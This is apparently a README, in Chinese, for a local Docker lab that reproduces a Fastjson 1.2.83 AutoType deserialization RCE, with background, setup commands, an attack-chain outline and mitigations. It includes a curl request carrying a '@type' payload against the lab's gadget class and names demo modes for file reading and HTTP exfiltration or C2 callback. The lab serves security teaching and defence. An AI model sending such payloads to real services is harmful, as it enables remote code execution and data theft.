# Fastjson 1.2.83 AutoType RCE 复现实验室

> 根据长亭安全应急响应中心 2026年7月20日通告复现  
> 参考资料：[X/Twitter - k_firsov](https://x.com/k_firsov/status/2078872293745570032)

## 📋 漏洞背景

Fastjson 是阿里巴巴开源的 Java JSON 解析库，凭借其高性能和简洁的 API 在 Java 生态中占据主导地位。2026 年 7 月，安全研究人员发现存在利用 Fastjson `AutoType` 特性绕过黑名单限制、实现远程代码执行的漏洞（CVE 编号待公布）。

**影响版本：** Fastjson <= 1.2.83

**漏洞原理：** Fastjson 在处理 JSON 中的 `@type` 字段时，会根据该值动态加载并实例化 Java 类。如果应用未正确配置白名单或启用了危险选项，攻击者可以构造恶意 JSON 触发任意类的 setter/构造函数副作用，从而实现 RCE。

## 🚀 快速开始

### 方式一：一键运行

```bash
# 1. 编译项目
mvn -q package

# 2. 启动 Docker Compose
docker compose up -d --build

# 3. 运行演示脚本
chmod +x scripts/demo.sh
./scripts/demo.sh all
```

### 方式二：手动分步

```bash
# 编译
mvn -q package

# 启动服务
docker compose up -d --build

# 等待服务就绪
sleep 10

# 健康检查
curl http://127.0.0.1:18080/actuator/health

# 发送恶意 Payload
curl -X POST http://127.0.0.1:18080/parse \
  -H "Content-Type: application/json" \
  -d '{"@type":"lab.fastjson.vuln.DemoRceGadget","markerPath":"/tmp/fastjson-rce-marker.txt"}'

# 查看执行结果
curl http://127.0.0.1:18080/marker
```

## 🎯 演示脚本

```bash
./scripts/demo.sh basic    # 基础 RCE 演示
./scripts/demo.sh file     # File 协议 RCE（任意文件读取）
./scripts/demo.sh http     # HTTP 协议 RCE（数据外带/C2 回连）
./scripts/demo.sh multi    # 多属性 setter 副作用
./scripts/demo.sh safe     # SafeMode 防御对比
./scripts/demo.sh audit    # 漏洞代码审计指南
./scripts/demo.sh all      # 运行所有演示（推荐）
```

## 🔬 环境架构

```
┌─────────────────────────────────────────────────────┐
│           Docker Compose                            │
│                                                     │
│  ┌───────────────────────────────────────────────┐  │
│  │  fastjson-rce-lab (Java 21 + Spring)          │  │
│  │                                               │  │
│  │  /parse   ← 反序列化入口（危险）               │  │
│  │  /marker  ← 验证 RCE 结果                      │  │
│  │  /health  ← 健康检查                           │  │
│  │                                               │  │
│  │  Fastjson 1.2.83                              │  │
│  │  AutoType: ENABLED                            │  │
│  │  Accept: lab.fastjson.*                       │  │
│  └───────────────────────────────────────────────┘  │
│                     ↕                               │
│  ┌───────────────────────────────────────────────┐  │
│  │  mock-http-server (Java 21)                   │  │
│  │                                               │  │
│  │  :9090/exfil ← 接收 HTTP 外带请求             │  │
│  │  记录日志到 /tmp/fastjson-http-exfil.log       │  │
│  └───────────────────────────────────────────────┘  │
│                                                     │
└─────────────────────────────────────────────────────┘
```

## 🛡️ 防御方案

### 推荐方案

1. **升级到 Fastjson2**（最彻底）
2. **启用 SafeMode**：
   ```java
   ParserConfig.getGlobalInstance().setSafeMode(true);
   ```
3. **使用 noneautotype 构建版本**

### 临时缓解

```java
// 方法 1: 禁用 AutoType
JSON.parseObject(body, Object.class, Feature.IgnoreAutoType);

// 方法 2: 设置 JVM 参数
// -Dfastjson.parser.safeMode=true

// 方法 3: 在 API 边界过滤 @type
if (body.contains("@type")) {
    throw new SecurityException("Forbidden @type in JSON");
}
```

## 🔍 源码审计要点

| 文件 | 说明 |
|------|------|
| `src/main/java/lab/fastjson/FastjsonRceLabApplication.java` | 启用 AutoType 配置 |
| `src/main/java/lab/fastjson/web/ParseController.java` | `/parse` 反序列化入口 |
| `src/main/java/lab/fastjson/vuln/DemoRceGadget.java` | Gadget 类（setter 含副作用） |
| `src/main/java/lab/fastjson/vuln/FileReadGadget.java` | File 协议 RCE Gadget |
| `src/main/java/lab/fastjson/vuln/HttpExfilGadget.java` | HTTP 协议 RCE Gadget |
| `docs/fastjson-1.2.83-audit.md` | 详细审计报告 |

### 攻击链

```
攻击者提交 JSON
    ↓
JSON.parseObject() 检测到 @type
    ↓
ParserConfig.checkAutoType() 解析类名
    ↓
类在白名单内 → 加载该类
    ↓
JavaBeanDeserializer 调用 setter
    ↓
setter 中的恶意代码执行
    ↓
RCE 达成
```

## 🧹 清理

```bash
docker compose down --volumes
rm -f /tmp/fastjson-rce-marker.txt
rm -f /tmp/fastjson-rce-demo.log
rm -f /tmp/fastjson-http-exfil.log
```

## ⚠️ 安全警告

本项目仅用于**安全研究和教学目的**，部署在本地隔离环境中。请勿在生产环境使用此配置。

## 📚 参考资料

- [长亭安全应急响应中心通告](https://mp.weixin.qq.com/s/cfz3mrZdnobLEjQ9f6UWjA)
- [k_firsov on X](https://x.com/k_firsov/status/2078872293745570032)
- [Fastjson GitHub](https://github.com/alibaba/fastjson)
- [Fastjson2 迁移指南](https://github.com/alibaba/fastjson2)
